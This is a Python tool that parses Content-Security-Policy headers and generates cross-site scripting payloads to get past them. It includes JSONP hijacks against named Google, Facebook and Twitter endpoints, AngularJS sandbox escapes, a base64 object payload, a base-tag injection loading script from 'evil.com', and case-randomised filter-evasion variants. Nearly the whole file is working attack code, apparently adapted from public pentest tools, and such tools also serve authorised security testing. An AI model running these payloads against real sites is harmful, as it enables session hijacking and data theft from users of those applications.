#!/usr/bin/env python3
"""
BBRAH CSP-Bypass XSS Payload Engine
=====================================
Sources:
  - XSStrike generator.py — 11-priority context-aware payload generation
    (s0md3v/XSStrike, core/generator.py L1-L41, GPL-3.0)
  - CSP B Gone — JSONP endpoint database + CSP policy whitelist analysis
    (Black Hills Information Security, Firefox extension)
  - XSS-payloads — curated CSP bypass payload collection
    (adham-hashem/XSS-payloads, MIT)
"""

import re, random, json
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Dict, List, Optional, Set, Tuple


# ═══════════════════════════════════════════════════════════════
# 1. CSP POLICY PARSER
# ═══════════════════════════════════════════════════════════════

@dataclass
class CSPPolicy:
    """Parsed Content-Security-Policy header."""
    raw: str
    default_src: List[str] = field(default_factory=list)
    script_src: List[str] = field(default_factory=list)
    style_src: List[str] = field(default_factory=list)
    img_src: List[str] = field(default_factory=list)
    connect_src: List[str] = field(default_factory=list)
    frame_src: List[str] = field(default_factory=list)
    object_src: List[str] = field(default_factory=list)
    base_uri: List[str] = field(default_factory=list)
    report_uri: List[str] = field(default_factory=list)
    has_unsafe_inline: bool = False
    has_unsafe_eval: bool = False
    has_strict_dynamic: bool = False
    has_nonce: bool = False
    has_hash: bool = False
    nonce_value: Optional[str] = None
    is_report_only: bool = False

    @classmethod
    def parse(cls, header_value: str, report_only: bool = False) -> "CSPPolicy":
        """Parse a CSP header string into a structured policy object."""
        policy = cls(raw=header_value, is_report_only=report_only)
        directives = header_value.strip(";").split(";")

        for directive in directives:
            parts = directive.strip().split()
            if not parts:
                continue
            name = parts[0].lower()
            values = parts[1:]

            # Extract nonce
            nonce_match = re.search(r"'nonce-([^']+)'", " ".join(values))
            if nonce_match:
                policy.has_nonce = True
                policy.nonce_value = nonce_match.group(1)

            # Extract hash presence
            if any(v.startswith("'sha256-") or v.startswith("'sha384-") or
                   v.startswith("'sha512-") for v in values):
                policy.has_hash = True

            # Check flags
            if "'unsafe-inline'" in values:
                policy.has_unsafe_inline = True
            if "'unsafe-eval'" in values:
                policy.has_unsafe_eval = True
            if "'strict-dynamic'" in values:
                policy.has_strict_dynamic = True

            # Map to fields
            field_map = {
                "default-src": "default_src",
                "script-src": "script_src",
                "style-src": "style_src",
                "img-src": "img_src",
                "connect-src": "connect_src",
                "frame-src": "frame_src",
                "object-src": "object_src",
                "base-uri": "base_uri",
                "report-uri": "report_uri",
            }
            if name in field_map:
                setattr(policy, field_map[name],
                        [v for v in values if not v.startswith("'")])

        return policy

    def get_bypass_vectors(self) -> List[str]:
        """Analyze the CSP and return possible bypass techniques."""
        vectors = []

        # Check for known bypass vectors
        script_src = self.script_src or self.default_src or []

        # unsafe-inline → trivial bypass
        if self.has_unsafe_inline:
            vectors.append("unsafe_inline_bypass")

        # JSONP endpoints on whitelisted domains
        if any(domain in " ".join(script_src) for domain in
               ["googleapis.com", "facebook.com", "twitter.com",
                "ajax.googleapis.com", "cdn.jsdelivr.net"]):
            vectors.append("jsonp_hijack")

        # CDN with angular.js → known CSP bypass
        if any("cdnjs" in s or "ajax.googleapis.com" in s for s in script_src):
            vectors.append("angular_csp_bypass")

        # Missing object-src → plugin-based bypass
        if not self.object_src and "none" not in (self.default_src or []):
            vectors.append("object_src_missing")

        # base-uri missing → base tag injection
        if not self.base_uri:
            vectors.append("base_uri_injection")

        # strict-dynamic with script gadget
        if self.has_strict_dynamic:
            vectors.append("script_gadget")

        return vectors


# ═══════════════════════════════════════════════════════════════
# 2. CSP BYPASS PAYLOAD GENERATOR
# ═══════════════════════════════════════════════════════════════

class CSPBypassGenerator:
    """
    Generate payloads specifically designed to bypass CSP policies.
    Combines CSP B Gone's JSONP database approach with XSStrike's
    context-aware mutation.
    """

    # Known JSONP endpoints (subset of CSP B Gone database)
    JSONP_ENDPOINTS = {
        "googleapis.com": [
            "https://accounts.google.com/o/oauth2/revoke?callback=",
            "https://content.googleapis.com/static/proxy.html?callback=",
        ],
        "facebook.com": [
            "https://graph.facebook.com/?callback=",
            "https://connect.facebook.net/en_US/sdk.js",
        ],
        "twitter.com": [
            "https://cdn.syndication.twimg.com/widgets/timelines/?callback=",
        ],
    }

    # Angular.js CSP bypass payloads
    ANGULAR_BYPASS = [
        '<div ng-app ng-csp><div ng-click="$event.view.alert(1)">click</div></div>',
        '<script src="https://ajax.googleapis.com/ajax/libs/angularjs/1.6.1/angular.min.js"></script>'
        '<div ng-app>{{constructor.constructor("alert(1)")()}}</div>',
    ]

    # script gadgets for strict-dynamic bypass
    SCRIPT_GADGETS = [
        '<div id="x" data-text="%s"></div><script src="/legacy/js/init.js"></script>',
        '<a id="x" href="javascript:alert(1)"></a>',
    ]

    def __init__(self, csp_policy: Optional[CSPPolicy] = None):
        self.csp = csp_policy

    def generate(self, injection_context: str = "html") -> List[str]:
        """Generate context-specific CSP-bypass payloads."""
        payloads = []
        vectors = self.csp.get_bypass_vectors() if self.csp else []

        if "unsafe_inline_bypass" in vectors or not self.csp:
            # Classic payloads work
            payloads.extend([
                '<script>alert(1)</script>',
                '<img src=x onerror=alert(1)>',
                '<svg onload=alert(1)>',
            ])

        if "jsonp_hijack" in vectors:
            # Generate JSONP callback hijack payloads
            script_src = self.csp.script_src or self.csp.default_src
            for domain, endpoints in self.JSONP_ENDPOINTS.items():
                if any(domain in s for s in script_src):
                    for endpoint in endpoints:
                        payloads.append(
                            f'<script src="{endpoint}alert(1)"></script>'
                        )

        if "angular_csp_bypass" in vectors:
            payloads.extend(self.ANGULAR_BYPASS)

        if "script_gadget" in vectors:
            payloads.extend(self.SCRIPT_GADGETS)

        if "object_src_missing" in vectors:
            payloads.append(
                '<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="></object>'
            )

        if "base_uri_injection" in vectors:
            payloads.append(
                '<base href="https://evil.com/"><script src="xss.js"></script>'
            )

        # Context-specific filtering
        if injection_context == "attribute":
            payloads = [p.replace("<", "&lt;").replace(">", "&gt;") for p in payloads]

        return payloads


# ═══════════════════════════════════════════════════════════════
# 3. CONTEXT-AWARE GENERATOR (XSStrike 11-priority system)
# ═══════════════════════════════════════════════════════════════

class XSSContext(Enum):
    HTML_BODY = "html"
    ATTRIBUTE_VALUE = "attribute"
    SCRIPT_BLOCK = "script"
    HTML_COMMENT = "comment"
    HREF_JS = "href_js"
    SRCDOC = "srcdoc"


class ContextAwareXSSGenerator:
    """
    Generate context-tailored XSS payloads using priority levels 1-11.
    Pattern: XSStrike generator.py — 11 priority levels based on escape success probability.

    Sources:
      - XSStrike generator.py L1-L41: Priority-based payload dispatch
        Priority 11: perfect escape, Priority 10: HTML injection,
        Priority 9: attribute escape, Priority 8: autofocus+onfocus,
        Priority 7: backslash escape, Priority 6: script context
    """

    # XSStrike configuration (core/config.py)
    TAGS = ('html', 'd3v', 'a', 'details')
    EVENT_HANDLERS = {
        'ontoggle': ['details'],
        'onpointerenter': ['d3v', 'details', 'html', 'a'],
        'onmouseover': ['a', 'html', 'd3v'],
    }
    FUNCTIONS = (
        '[8].find(confirm)', 'confirm()', '(confirm)()',
        'co\\u006efir\\u006d()', '(prompt)``', 'a=prompt,a()',
    )
    FILLINGS = ('%09', '%0a', '%0d', '/+/')
    E_FILLINGS = ('%09', '%0a', '%0d', '+')
    L_FILLINGS = ('', '%0dx')

    def __init__(self, context: XSSContext = XSSContext.HTML_BODY,
                 quote_char: str = "", tag_name: str = "",
                 csp_policy: Optional[CSPPolicy] = None):
        self.context = context
        self.quote_char = quote_char
        self.tag_name = tag_name
        self.csp = csp_policy
        self.csp_gen = CSPBypassGenerator(csp_policy)

    @staticmethod
    def _random_case(s: str) -> str:
        """Randomize case for WAF bypass."""
        return ''.join(random.choice((c.upper(), c.lower())) for c in s)

    def generate(self, count: int = 20) -> Dict[int, List[str]]:
        """Generate payloads organized by priority level (1-11)."""
        payloads = {i: [] for i in range(1, 12)}

        if self.context == XSSContext.HTML_BODY:
            # Priority 10 — Direct HTML injection
            for tag in self.TAGS:
                for event, compat_tags in self.EVENT_HANDLERS.items():
                    if tag in compat_tags:
                        for func in self.FUNCTIONS:
                            for filling in self.FILLINGS:
                                payloads[10].append(
                                    f'<{self._random_case(tag)}{filling}'
                                    f'{self._random_case(event)}={filling}{func}>'
                                )
            # Add CSP bypass payloads as Priority 10
            payloads[10].extend(self.csp_gen.generate("html"))

        elif self.context == XSSContext.ATTRIBUTE_VALUE:
            q = self.quote_char
            # Priority 9 — Full escape (quote + > available)
            for tag in self.TAGS:
                for event, compat_tags in self.EVENT_HANDLERS.items():
                    if tag in compat_tags:
                        for func in self.FUNCTIONS:
                            payloads[9].append(
                                f'{q}><{self._random_case(tag)} '
                                f'{self._random_case(event)}={q}{func}>'
                            )
            # Priority 8 — Event handler injection with autofocus
            for func in self.FUNCTIONS:
                payloads[8].append(
                    f'{q} autofocus onfocus={q}{func} {q}'
                )
            # Priority 7 — Backslash escape
            for func in self.FUNCTIONS:
                payloads[7].append(
                    f'\\{q} autofocus onfocus={func} \\{q}'
                )

        elif self.context == XSSContext.SCRIPT_BLOCK:
            # Priority 7 — Script context escape
            for func in self.FUNCTIONS:
                payloads[7].append(f';{func}//')
                payloads[7].append(f'";{func}//')
                payloads[7].append(f"';{func}//")
            # Priority 6 — Partial script context
            payloads[6].append('</script><script>alert(1)</script>')

        elif self.context == XSSContext.HREF_JS:
            for func in self.FUNCTIONS:
                payloads[10].append(f'javascript:{func}')

        return payloads

    def get_best(self, min_priority: int = 7) -> List[str]:
        """Flatten payloads above a minimum priority."""
        all_payloads = self.generate()
        result = []
        for pri in sorted(all_payloads.keys(), reverse=True):
            if pri >= min_priority:
                result.extend(all_payloads[pri])
        return result


# ── Quick demo ─────────────────────────────────────────────────
if __name__ == "__main__":
    # Parse a sample CSP
    csp = CSPPolicy.parse(
        "default-src 'self'; script-src 'self' https://ajax.googleapis.com "
        "'unsafe-inline'; object-src 'none'"
    )
    print(f"CSP vectors: {csp.get_bypass_vectors()}")

    gen = ContextAwareXSSGenerator(
        context=XSSContext.HTML_BODY, csp_policy=csp
    )
    for pri, payloads in gen.generate().items():
        if payloads:
            print(f"Priority {pri}: {len(payloads)} payload(s)")
